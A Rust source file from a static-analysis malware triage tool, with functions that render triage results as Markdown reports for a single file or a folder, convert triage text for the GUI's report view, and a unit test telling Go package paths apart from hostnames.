/// The triage summary as a Markdown report (same facts as the text output, ready to paste).
pub fn triage_md(text: &str, explain: bool) -> String {
    #[derive(PartialEq)]
    enum Sec { Fields, Reasons, Steps }
    let mut sec = Sec::Fields;
    let mut fields: Vec<(String, String)> = Vec::new();
    let mut reasons: Vec<(String, String, Option<String>)> = Vec::new();
    let mut steps: Vec<String> = Vec::new();
    let mut note = String::new();
    for raw in text.lines() {
        let l = raw.trim_end();
        let t = l.trim();
        if t == "TRIAGE" || (t.is_empty() && sec == Sec::Fields) { continue; }
        if t == "top reasons:" { sec = Sec::Reasons; continue; }
        if t == "next steps:" { sec = Sec::Steps; continue; }
        if t.starts_with("static analysis only") { note = t.to_string(); continue; }
        match sec {
            Sec::Fields => {
                if let Some((k, v)) = l.split_once(':') { fields.push((k.trim().to_string(), v.trim().to_string())); }
                else if !t.is_empty() { fields.push((String::new(), t.to_string())); }
            }
            Sec::Reasons => {
                if let Some(m) = t.strip_prefix("meaning:") {
                    if let Some(last) = reasons.last_mut() { last.2 = Some(m.trim().to_string()); }
                    continue;
                }
                match t.strip_prefix('[').and_then(|r| r.split_once(']')) {
                    Some((sev, txt)) => reasons.push((sev.trim().to_string(), txt.trim().to_string(), None)),
                    None => reasons.push((String::new(), t.to_string(), None)),
                }
            }
            Sec::Steps => steps.push(t.to_string()),
        }
    }
    let subject = steps.first().and_then(|s| s.split_whitespace().nth(1)).map(|p| p.to_string()).unwrap_or_else(|| "file".into());
    let esc = |v: &str| v.replace('|', "\\|");
    let mut o = format!("# Don triage report: {}\n\n", esc(&subject));
    o.push_str("| field | value |\n|---|---|\n");
    for (k, v) in &fields {
        o.push_str(&format!("| {} | {} |\n", esc(k), esc(v)));
    }
    if !reasons.is_empty() {
        o.push_str("\n## Top reasons\n\n");
        if explain && reasons.iter().any(|r| r.2.is_some()) {
            o.push_str("| severity | reason | meaning |\n|---|---|---|\n");
            for (sev, txt, m) in &reasons {
                o.push_str(&format!("| {} | {} | {} |\n", esc(sev), esc(txt), esc(m.as_deref().unwrap_or(""))));
            }
        } else {
            o.push_str("| severity | reason |\n|---|---|\n");
            for (sev, txt, _) in &reasons {
                o.push_str(&format!("| {} | {} |\n", esc(sev), esc(txt)));
            }
        }
    }
    if !steps.is_empty() {
        o.push_str("\n## Next steps\n\n```text\n");
        for s in &steps { o.push_str(s); o.push('\n'); }
        o.push_str("```\n");
    }
    if !note.is_empty() { o.push_str(&format!("\n> {note}\n")); }
    o
}

/// Folder triage as a Markdown table, same rows as the CSV (highest score first).
pub fn batch_md(dir: &std::path::Path, min_score: u32) -> String {
    let total = match list_files(dir) { Ok(v) => v.len(), Err(e) => return format!("cannot read folder {}: {e}\n", dir.display()) };
    let csv = batch_csv_min(dir, min_score);
    let mut lines = csv.lines();
    lines.next();
    let rows: Vec<Vec<String>> = lines.filter(|l| !l.trim().is_empty()).map(split_csv_line).collect();
    let esc = |v: &str| v.replace('|', "\\|");
    let mut o = format!("# Don folder triage: {}\n\n", dir.display());
    if min_score > 0 {
        o.push_str(&format!("{total} files in the folder, showing {} with score >= {min_score}, highest score first.\n\n", rows.len()));
    } else {
        o.push_str(&format!("{total} files, highest score first.\n\n"));
    }
    o.push_str("| file | type | verdict | score | sha256 |\n|---|---|---|---|---|\n");
    for r in &rows {
        let g = |i: usize| esc(&r.get(i).cloned().unwrap_or_default());
        o.push_str(&format!("| {} | {} | {} | {} | {} |\n", g(0), g(1), g(2), g(3), g(4)));
    }
    o.push_str("\n> static analysis only: no file was run.\n");
    o
}

/// Turn formatted triage text into a ScriptReport so the GUI's report view
/// can show any non-PE file (kind line, score, reasons with meanings).
pub fn to_report(t: &str) -> crate::script_scan::ScriptReport {
    let mut kind = String::new();
    let mut score = 0u32;
    let mut findings: Vec<crate::script_scan::Finding> = Vec::new();
    let mut in_reasons = false;
    for line in t.lines() {
        if let Some(v) = line.strip_prefix("file type :") { kind = v.trim().to_string(); }
        if line.starts_with("verdict") {
            if let Some(rest) = line.split("score ").nth(1) {
                score = rest.split('/').next().and_then(|x| x.trim().parse().ok()).unwrap_or(0);
            }
        }
        if line.starts_with("top reasons") { in_reasons = true; continue; }
        if line.starts_with("next steps") || line.starts_with("static analysis") { in_reasons = false; }
        if in_reasons {
            let l = line.trim();
            let mut matched = false;
            for sev in ["high", "warn", "info"] {
                if let Some(rest) = l.strip_prefix(&format!("[{sev}]")) {
                    findings.push(crate::script_scan::Finding { kind: "triage".into(), severity: sev.into(), layer: 0, value: rest.trim().to_string(), note: String::new() });
                    matched = true;
                }
            }
            if !matched {
                if let Some(m) = l.strip_prefix("meaning:") {
                    if let Some(f) = findings.last_mut() { f.note = m.trim().to_string(); }
                }
            }
        }
    }
    crate::script_scan::ScriptReport { file_kind: kind, layers: 0, score, findings }
}

#[cfg(test)]
mod pkg_path_tests {
    use super::looks_like_package_path;

    #[test]
    fn go_package_paths_are_not_hosts() {
        for d in ["reflect.flag.ro", "runtime.work", "runtime.link", "map.group", "errors.is"] {
            assert!(looks_like_package_path(d), "{d} is a package path");
        }
        for d in ["evil.example.com", "c2.evil.tech", "godebugs.info", "ro.hu"] {
            assert!(!looks_like_package_path(d), "{d} is not a package path");
        }
    }
}
